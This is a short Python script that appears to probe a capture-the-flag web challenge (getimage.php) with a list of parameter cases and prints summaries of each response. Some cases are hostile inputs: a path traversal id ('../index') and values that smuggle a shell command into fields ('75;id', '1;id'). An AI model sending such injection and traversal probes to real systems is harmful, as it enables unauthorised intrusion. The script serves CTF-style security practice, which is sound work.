#!/usr/bin/env python3
import hashlib
import re
from urllib.parse import urlencode

import requests

BASE = "http://challenges.ringzer0ctf.com:10327/getimage.php"

CASES = [
    {"id": "1", "quality": "75"},
    {"id": "2", "quality": "75"},
    {"id": "5", "quality": "75"},
    {"id": "0", "quality": "75"},
    {"id": "6", "quality": "75"},
    {"id": "../index", "quality": "75"},
    {"id": "1", "quality": "100"},
    {"id": "1", "quality": "0"},
    {"id": "1", "quality": "75abc"},
    {"id": "1", "quality": "75;id"},
    {"id": "1;id", "quality": "75"},
]

for params in CASES:
    url = BASE + "?" + urlencode(params)
    try:
        r = requests.get(url, timeout=10)
        body = r.content
        printable = re.sub(rb"[^ -~\n\r\t]", b".", body[:300])
        print("==", params)
        print("status", r.status_code, "ctype", r.headers.get("content-type"), "len", len(body), "sha256", hashlib.sha256(body).hexdigest()[:20])
        print(printable.decode("latin1", "replace").replace("\n", "\\n")[:500])
    except Exception as e:
        print("ERR", params, type(e).__name__, e)
